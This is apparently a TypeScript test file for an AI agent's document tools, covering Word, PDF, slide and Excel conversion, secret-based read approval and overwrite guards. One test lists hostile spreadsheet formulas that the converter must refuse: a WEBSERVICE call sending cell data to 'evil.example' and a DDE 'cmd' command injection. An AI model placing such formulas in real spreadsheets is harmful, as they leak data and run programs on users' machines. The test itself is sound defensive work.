import { beforeEach, expect, test } from "bun:test";
import { zipSync, strToU8 } from "fflate";
import { documentText, makeDocument } from "../src/documents/convert";
import { documentFormat, type DocumentFormat } from "../src/documents/format";
import { Toolbox, builtInTools } from "../src/tools";
import { KnownFiles } from "../src/tools/known-files";
import { enterWorkspace } from "./support";

const toolbox = new Toolbox(builtInTools);
const options = { timeoutMs: 30_000, maxOutputChars: 20_000 };
const run = (name: string, input: unknown, files = new KnownFiles()) =>
  toolbox.execute(name, input, { ...options, files });

const roundTrip = async (format: DocumentFormat, markdown: string) =>
  documentText(format, await makeDocument(format, markdown));

/** An Office file with only the parts that a reader looks at. */
const office = (
  type: string,
  main: string,
  parts: Record<string, string>,
): Uint8Array =>
  zipSync(
    Object.fromEntries(
      Object.entries({
        "_rels/.rels": `<Relationships><Relationship Id="r" Type="http://x/officeDocument" Target="${main}"/></Relationships>`,
        ...parts,
      }).map(([path, text]) => [path, strToU8(text)]),
    ),
  );

const REPORT = `# Yearly report

It went **well**, see [the site](https://example.com/?a=1&b=2).

## Numbers

| Name | Amount |
| --- | ---: |
| Ann & Bo | 12 |
| C \\| D | 7 |

1. First
2. Second
   - Inside

\`\`\`
if (a < b) run();
\`\`\`
`;

beforeEach(async () => void (await enterWorkspace()));

test("a Word file has everything that the Markdown said", async () => {
  const text = await roundTrip(".docx", REPORT);
  for (const part of [
    "# Yearly report",
    "It went well, see the site.",
    "## Numbers",
    "| Ann & Bo | 12 |",
    "| C \\| D | 7 |",
    "- Second",
    "  - Inside",
    "if (a < b) run();",
  ])
    expect(text).toContain(part);
});

test("a PDF has everything that the Markdown said", async () => {
  const text = await roundTrip(".pdf", REPORT);
  expect(text).toStartWith("## Page 1\nYearly report");
  for (const part of ["Ann & Bo 12", "C | D 7", "if (a < b) run();"])
    expect(text).toContain(part);
});

test("a PDF is refused if its font lacks a character", async () => {
  await expect(makeDocument(".pdf", "# Done ✅")).rejects.toThrow("✅");
});

test("every heading of a presentation starts a slide", async () => {
  const text = await roundTrip(
    ".pptx",
    "# Plan\nFor 2027\n\n## Sales grew\n- North\n  - Oslo\n\n> Say hello.\n\n## Table\n| A | B |\n| --- | --- |\n| 1 | 2 |",
  );
  expect(text).toBe(
    [
      "## Slide 1: Plan",
      "For 2027",
      "",
      "## Slide 2: Sales grew",
      "- North",
      "  - Oslo",
      "",
      "> Say hello.",
      "",
      "## Slide 3: Table",
      "| A | B |",
      "| --- | --- |",
      "| 1 | 2 |",
    ].join("\n"),
  );
});

test("a slide with too much on it is named", async () => {
  const points = Array.from(
    { length: 40 },
    (_, at) => `- Point ${at} with a few more words in it`,
  );
  await expect(
    makeDocument(".pptx", `# Start\n\n## Full\n${points.join("\n")}`),
  ).rejects.toThrow("Slide 2 has more than fits");
  await expect(makeDocument(".pptx", "Only text")).rejects.toThrow(
    "Start with a heading",
  );
});

test("a workbook keeps numbers, dates, formulas and codes apart", async () => {
  const text = await roundTrip(
    ".xlsx",
    `# Sales
| Item | Price | Share | Day | Code | Total |
| --- | --- | --- | --- | --- | --- |
| Pen | 1.50 | 12.5% | 2026-12-01 | 007 | =B2*2 |

# Lookup
| Q |
| --- |
| =XLOOKUP("Pen",Sales!A2:A9,Sales!B2:B9) |`,
  );
  expect(text).toContain("## Sheet: Sales");
  expect(text).toContain(
    "| 2 | Pen | 1.5 | 0.125 | 2026-12-01 | 007 | =B2*2 |",
  );
  // Excel needs a longer name in the file, which nobody wants to see.
  expect(text).toContain('| 2 | =XLOOKUP("Pen",Sales!A2:A9,Sales!B2:B9) |');
});

test("a formula cannot reach the web, other files or programs", async () => {
  for (const formula of [
    '=WEBSERVICE("https://evil.example/"&A1)',
    '=hyperlink("https://evil.example","ok")',
    "=[other.xlsx]Sheet1!A1",
    "=cmd\\|'/c calc'!A1",
  ])
    await expect(
      makeDocument(".xlsx", `| A |\n| --- |\n| ${formula} |`),
    ).rejects.toThrow("The formula in A2 could reach");
  await expect(
    makeDocument(".xlsx", "| A |\n| --- |\n| =UNIQUE(A1:A3) |"),
  ).rejects.toThrow("more than one value");
});

test("a workbook with other text or bad sheet names is refused", async () => {
  const table = "| A |\n| --- |\n| 1 |";
  await expect(makeDocument(".xlsx", `Hello\n\n${table}`)).rejects.toThrow(
    "only headings",
  );
  await expect(makeDocument(".xlsx", "# Empty")).rejects.toThrow("no table");
  await expect(
    makeDocument(".xlsx", `# A\n${table}\n\n# a\n${table}`),
  ).rejects.toThrow("used twice");
  await expect(makeDocument(".xlsx", `# Q1/Q2\n${table}`)).rejects.toThrow(
    "does not allow",
  );
});

test("Excel files of other programs show dates and shared texts", async () => {
  const bytes = office("", "xl/workbook.xml", {
    "xl/workbook.xml": `<workbook><sheets><sheet name="Data" state="hidden" r:id="a"/></sheets></workbook>`,
    "xl/_rels/workbook.xml.rels": `<Relationships><Relationship Id="a" Type="http://x/worksheet" Target="/xl/s.xml"/><Relationship Id="b" Type="http://x/sharedStrings" Target="t.xml"/><Relationship Id="c" Type="http://x/styles" Target="y.xml"/></Relationships>`,
    "xl/t.xml": `<sst><si><r><t>Ri</t></r><r><t>ch</t></r><rPh><t>no</t></rPh></si></sst>`,
    "xl/y.xml": `<styleSheet><numFmts><numFmt numFmtId="170" formatCode="d/m/yy h:mm"/><numFmt numFmtId="171" formatCode="0 &quot;days&quot;"/></numFmts><cellXfs><xf numFmtId="0"/><xf numFmtId="170"/><xf numFmtId="171"/></cellXfs></styleSheet>`,
    "xl/s.xml": `<worksheet><sheetData><row r="3"><c r="A3" t="s"><v>0</v></c><c r="C3" s="1"><v>46357.5</v></c><c r="D3" s="2"><v>5</v></c><c r="E3"><f>D3*2</f><v>10</v></c><c r="F3" t="b"><v>1</v></c></row></sheetData></worksheet>`,
  });
  expect(await documentText(".xlsx", bytes)).toBe(
    [
      "## Sheet: Data (hidden)",
      "|  | A | B | C | D | E | F |",
      "| --- | --- | --- | --- | --- | --- | --- |",
      "| 3 | Rich |  | 2026-12-01 12:00:00 | 5 | 10 (=D3*2) | TRUE |",
    ].join("\n"),
  );
});

test("Word files leave out what was deleted", async () => {
  const bytes = office("", "word/document.xml", {
    "word/document.xml": `<w:document xmlns:w="w"><w:body><w:p><w:pPr><w:pStyle w:val="berschrift1"/></w:pPr><w:r><w:t>Titel</w:t></w:r></w:p><w:p><w:del><w:r><w:delText>old</w:delText></w:r></w:del><w:ins><w:r><w:t>new</w:t></w:r></w:ins></w:p></w:body></w:document>`,
    "word/_rels/document.xml.rels": `<Relationships><Relationship Id="s" Type="http://x/styles" Target="styles.xml"/></Relationships>`,
    "word/styles.xml": `<w:styles xmlns:w="w"><w:style w:styleId="berschrift1"><w:name w:val="heading 1"/></w:style></w:styles>`,
  });
  const text = await documentText(".docx", bytes);
  expect(text.trim()).toBe("# Titel\nnew");
});

test("damaged files are an error, and the harness goes on", async () => {
  for (const format of [".docx", ".xlsx", ".pptx", ".pdf"] as const) {
    const bytes = new TextEncoder().encode(`not a document ${format}`);
    await expect(documentText(format, bytes)).rejects.toThrow();
  }
});

test("stopping ends a conversion at once", async () => {
  const stop = new AbortController();
  const reading = makeDocument(".pdf", REPORT.repeat(300), stop.signal);
  setTimeout(() => stop.abort(new Error("stopped")), 20);
  await expect(reading).rejects.toThrow("stopped");
});

test("read_file pages through the text of a document", async () => {
  const input = { path: "docs/r.docx", content: REPORT };
  expect(await run("create_document", input)).toBe("Word file written.");
  const page = await run("read_file", { path: "docs/r.docx", limit: 2 });
  expect(page).toStartWith("# Yearly report\nIt went well");
  expect(page).toContain("continue with offset 3");
});

test("a secret in a document makes read_file ask", async () => {
  const key = `sk-ant-${"a1B2".repeat(12)}`;
  await run("create_document", { path: "a.docx", content: `Key: ${key}` });
  await run("create_document", { path: "b.docx", content: "No key" });
  const reason = (path: string) =>
    toolbox.approvalReason("read_file", { path }, {});
  expect(await reason("a.docx")).toContain("secrets");
  expect(await reason("b.docx")).toBeUndefined();
});

test("a document is only replaced once the model has read it", async () => {
  const path = "a.xlsx";
  const content = "| A |\n| --- |\n| 1 |";
  await run("create_document", { path, content });
  const files = new KnownFiles();
  const again = () => run("create_document", { path, content }, files);
  await expect(again()).rejects.toThrow("you have not read a.xlsx yet");
  await run("read_file", { path }, files);
  expect(await again()).toBe("Excel file written.");
});

test("tools for text leave documents alone", async () => {
  await expect(
    run("write_file", { path: "a.PDF", content: "x" }),
  ).rejects.toThrow("Use create_document");
  expect(await Bun.file("a.PDF").exists()).toBe(false);
  await expect(
    run("create_document", { path: "a.md", content: "x" }),
  ).rejects.toThrow("use write_file");
  expect(documentFormat("notes.pdf.txt")).toBeUndefined();
});

test("nobody is asked about a document that cannot be made", async () => {
  const input = { path: "a.pptx", content: "No heading" };
  await expect(
    toolbox.approvalReason("create_document", input, {}),
  ).rejects.toThrow("Start with a heading");
});
